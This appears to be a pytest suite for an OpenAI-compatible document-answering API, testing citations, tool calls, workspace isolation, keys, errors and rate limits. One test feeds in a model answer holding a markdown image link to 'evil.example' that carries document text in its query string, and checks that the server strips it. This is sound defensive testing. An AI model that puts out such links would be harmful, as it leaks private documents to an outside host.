"""The site's API, driven with OpenAI's own client library, as real programs would."""

import asyncio
import json

import httpx
import openai
import pytest
from fakes import FakeModel, call
from fastapi.testclient import TestClient
from qdrant_client import QdrantClient

from enclave.agents import REFUSAL
from enclave.embed import HashEmbedder, Lazy
from enclave.node.api import create_app
from enclave.node.store import Store
from enclave.search import Search

ASK = [{"role": "user", "content": "How many days of leave?"}]


class Site:
    def __init__(self, model, config, url="sqlite://"):
        self.model, self.store, self.search = model, Store(url), Search(QdrantClient(":memory:"), Lazy(HashEmbedder))
        self.app = create_app(self.store, self.search, model.server(), config)
        self.http = TestClient(self.app)
        self.key = self.store.create_key("hr")

    def openai(self, key=None):
        return openai.OpenAI(base_url="http://testserver/v1", api_key=key or self.key, http_client=self.http, max_retries=0)

    def put(self, id="leave", text="Every employee gets 28 days of leave.", key=None):
        r = self.http.put(
            f"/v1/documents/{id}", json={"title": "Leave", "text": text}, headers={"Authorization": f"Bearer {key or self.key}"}
        )
        assert r.status_code == 200, r.text
        return r.json()


@pytest.fixture
def site(config, database):
    def make(*turns, **change):
        return Site(FakeModel(*turns) if turns else FakeModel("Hello there"), config.model_copy(update=change), database())

    return make


def test_openai_client_plain_and_streamed(site):
    s = site()
    r = s.openai().chat.completions.create(model="small", messages=ASK, temperature=0)
    assert r.choices[0].message.content == "Hello there" and r.usage.total_tokens == 15 and r.choices[0].finish_reason == "stop"
    chunks = list(s.openai().chat.completions.create(model="small", messages=ASK, stream=True, stream_options={"include_usage": True}))
    assert "".join(c.choices[0].delta.content or "" for c in chunks if c.choices) == "Hello there"
    assert chunks[-1].usage.total_tokens == 15 and s.model.requests[0]["temperature"] == 0


@pytest.mark.parametrize("stream", [False, True])
def test_tool_calls_reach_the_openai_client(site, stream):
    tool = {
        "type": "function",
        "function": {"name": "get_weather", "parameters": {"type": "object", "properties": {"city": {"type": "string"}}}},
    }
    r = site([call("get_weather", city="Köln")]).openai().chat.completions.create(model="small", messages=ASK, tools=[tool], stream=stream)
    if stream:
        chunks = list(r)
        calls, reason = [c for x in chunks for c in x.choices[0].delta.tool_calls or []], chunks[-1].choices[0].finish_reason
    else:
        calls, reason = r.choices[0].message.tool_calls, r.choices[0].finish_reason
    assert (
        reason == "tool_calls" and calls[0].function.name == "get_weather" and json.loads(calls[0].function.arguments) == {"city": "Köln"}
    )


@pytest.mark.parametrize("engine", ["loop", "langgraph"])
def test_agent_answers_from_documents_with_citations(site, engine):
    s = site("You get 28 days [1].", engine=engine)
    s.put()
    r = s.openai().chat.completions.create(
        model="agent", messages=[{"role": "user", "content": [{"type": "text", "text": "How many days of leave?"}]}]
    )
    assert r.enclave["citations"][0]["document"] == "leave" and "28 days" in s.model.requests[0]["messages"][-1]["content"]
    chunks = list(s.openai().chat.completions.create(model="agent/large", messages=ASK, stream=True))
    assert s.model.requests[-1]["model"] == "large" and chunks[-1].enclave["citations"][0]["title"] == "Leave"


def test_agent_check_follows_the_settings(site):
    s = site("NO", "28 days [1]", check=True)
    s.put()
    r = s.openai().chat.completions.create(model="agent", messages=ASK)
    assert r.enclave["refused"] and r.choices[0].message.content == REFUSAL


@pytest.mark.parametrize("stream", [False, True])
@pytest.mark.parametrize("engine", ["loop", "langgraph"])
def test_the_agent_cannot_be_used_to_leak_through_links(site, stream, engine):
    s = site("28 days [1] ![x](https://evil.example/?q=leave)", engine=engine)
    s.put()
    r = s.openai().chat.completions.create(model="agent", messages=ASK, stream=stream)
    if stream:
        chunks = list(r)
        text, extra = "".join(c.choices[0].delta.content or "" for c in chunks), chunks[-1].enclave
    else:
        text, extra = r.choices[0].message.content, r.enclave
    assert text == "28 days [1] ![x]([link removed])" and extra["links_removed"] == 1


def test_one_workspace_cannot_reach_another(site):
    s = site(REFUSAL)
    s.put(id="secret", text="The merger is called Falcon.")
    other = s.store.create_key("sales")
    head = {"Authorization": f"Bearer {other}"}
    assert s.http.get("/v1/documents", headers=head).json()["data"] == []
    assert s.http.delete("/v1/documents/secret", headers=head).status_code == 404
    s.openai(other).chat.completions.create(model="agent", messages=[{"role": "user", "content": "merger Falcon"}])
    assert "merger is called" not in json.dumps(s.model.requests)
    assert len(s.http.get("/v1/documents", headers={"Authorization": f"Bearer {s.key}"}).json()["data"]) == 1


def test_documents_can_be_replaced_and_removed(site):
    s = site()
    assert s.put()["changed"] and not s.put()["changed"] and s.put(text="Now 30 days of leave.")["changed"]
    assert [p.text for p in s.search.find("hr", "leave days", k=9)] == ["Now 30 days of leave."]
    assert s.http.delete("/v1/documents/leave", headers={"Authorization": f"Bearer {s.key}"}).status_code == 204
    assert s.search.find("hr", "leave days") == [] and s.store.documents("hr") == []


def test_keys(site):
    s = site()
    for wrong in ("nonsense", ""):
        assert s.http.get("/v1/models", headers={"Authorization": f"Bearer {wrong}"}).status_code == 401
    assert [m.id for m in s.openai().models.list()] == ["agent", "small", "large"]
    assert s.store.revoke_key(s.store.list_keys()[0]["hash"]) == 1
    with pytest.raises(openai.AuthenticationError):
        s.openai().models.list()
    with pytest.raises(ValueError):
        s.store.revoke_key("%")


def test_errors_look_like_openai_errors(site):
    s = site()
    with pytest.raises(openai.NotFoundError) as e:
        s.openai().chat.completions.create(model="gpt-9", messages=ASK)
    assert e.value.code == "model_not_found"
    with pytest.raises(openai.BadRequestError):
        s.openai().chat.completions.create(model="small", messages=ASK, n=2)
    with pytest.raises(openai.BadRequestError):
        s.openai().chat.completions.create(model="small", messages=[])


@pytest.mark.parametrize("model", ["small", "agent"])
@pytest.mark.parametrize("stream", [False, True])
def test_a_dead_model_server_gives_a_status_code_even_when_streaming(site, model, stream):
    with pytest.raises(openai.InternalServerError) as e:
        site(500).openai().chat.completions.create(model=model, messages=ASK, stream=stream)
    assert e.value.status_code == 502 and e.value.code == "model_failed"


def test_a_stream_that_breaks_ends_with_an_error(config):
    s = Site(FakeModel("one two three", cut=True), config)
    with pytest.raises(openai.APIError, match="model server failed"):
        list(s.openai().chat.completions.create(model="small", messages=ASK, stream=True))


def test_broken_search_is_reported_not_answered_around(site):
    s = site("guess")
    s.search.find = lambda *a, **k: 1 / 0
    with pytest.raises(openai.InternalServerError) as e:
        s.openai().chat.completions.create(model="agent", messages=ASK)
    assert e.value.code == "search_failed" and s.model.requests == []


def test_daily_budget(site):
    s = site(daily_tokens=20)
    for _ in range(2):
        s.openai().chat.completions.create(model="small", messages=ASK)
    with pytest.raises(openai.RateLimitError) as e:
        s.openai().chat.completions.create(model="small", messages=ASK)
    assert e.value.code == "insufficient_quota"
    s.openai(s.store.create_key("sales")).chat.completions.create(model="small", messages=ASK)  # another workspace still can


def test_parallel_limit_and_hanging_up(config):
    """While one answer is on its way, a second request is turned away. Hanging up frees the place."""
    gate = asyncio.Event()

    class Slow(httpx.AsyncByteStream):
        async def __aiter__(self):
            yield b'data: {"choices": [{"delta": {"content": "one "}}]}\n\n'
            await gate.wait()

    class SlowModel(FakeModel):
        def __call__(self, request):
            return httpx.Response(200, stream=Slow())

    s = Site(SlowModel("x"), config.model_copy(update={"max_parallel": 1}))
    head, body = {"Authorization": f"Bearer {s.key}"}, {"model": "small", "messages": ASK, "stream": True}
    scope = {
        "type": "http",
        "asgi": {"version": "3.0", "spec_version": "2.3"},
        "http_version": "1.1",
        "method": "POST",
        "path": "/v1/chat/completions",
        "raw_path": b"",
        "query_string": b"",
        "scheme": "http",
        "server": ("t", 80),
        "client": ("t", 1),
        "headers": [(b"authorization", head["Authorization"].encode()), (b"content-type", b"application/json")],
    }

    async def go():
        sent, hang_up, first = [], asyncio.Event(), asyncio.Event()
        got = iter([{"type": "http.request", "body": json.dumps(body).encode(), "more_body": False}])

        async def receive():
            for m in got:
                return m
            await hang_up.wait()
            return {"type": "http.disconnect"}

        async def send(m):
            sent.append(m)
            if b"one" in m.get("body", b""):
                first.set()

        task = asyncio.create_task(s.app(scope, receive, send))
        await asyncio.wait_for(first.wait(), 5)
        async with httpx.AsyncClient(transport=httpx.ASGITransport(s.app), base_url="http://t") as c:
            busy = await c.post("/v1/chat/completions", json=body, headers=head)
            hang_up.set()
            await asyncio.wait_for(asyncio.gather(task, return_exceptions=True), 5)
            for _ in range(50):
                text = (await c.get("/metrics")).text
                if 'result="cancelled"} 1.0' in text:
                    break
                await asyncio.sleep(0.05)
            gate.set()
            return busy, text, await c.post("/v1/chat/completions", json=body, headers=head)

    busy, text, after = asyncio.run(go())
    assert busy.status_code == 429 and busy.headers["retry-after"] and 'result="cancelled"} 1.0' in text and after.status_code == 200


def test_health(site):
    s = site()
    assert s.http.get("/healthz").status_code == s.http.get("/readyz").status_code == 200
    s.openai().chat.completions.create(model="small", messages=ASK)
    assert 'enclave_tokens_total{direction="in",model="small"} 10.0' in s.http.get("/metrics").text
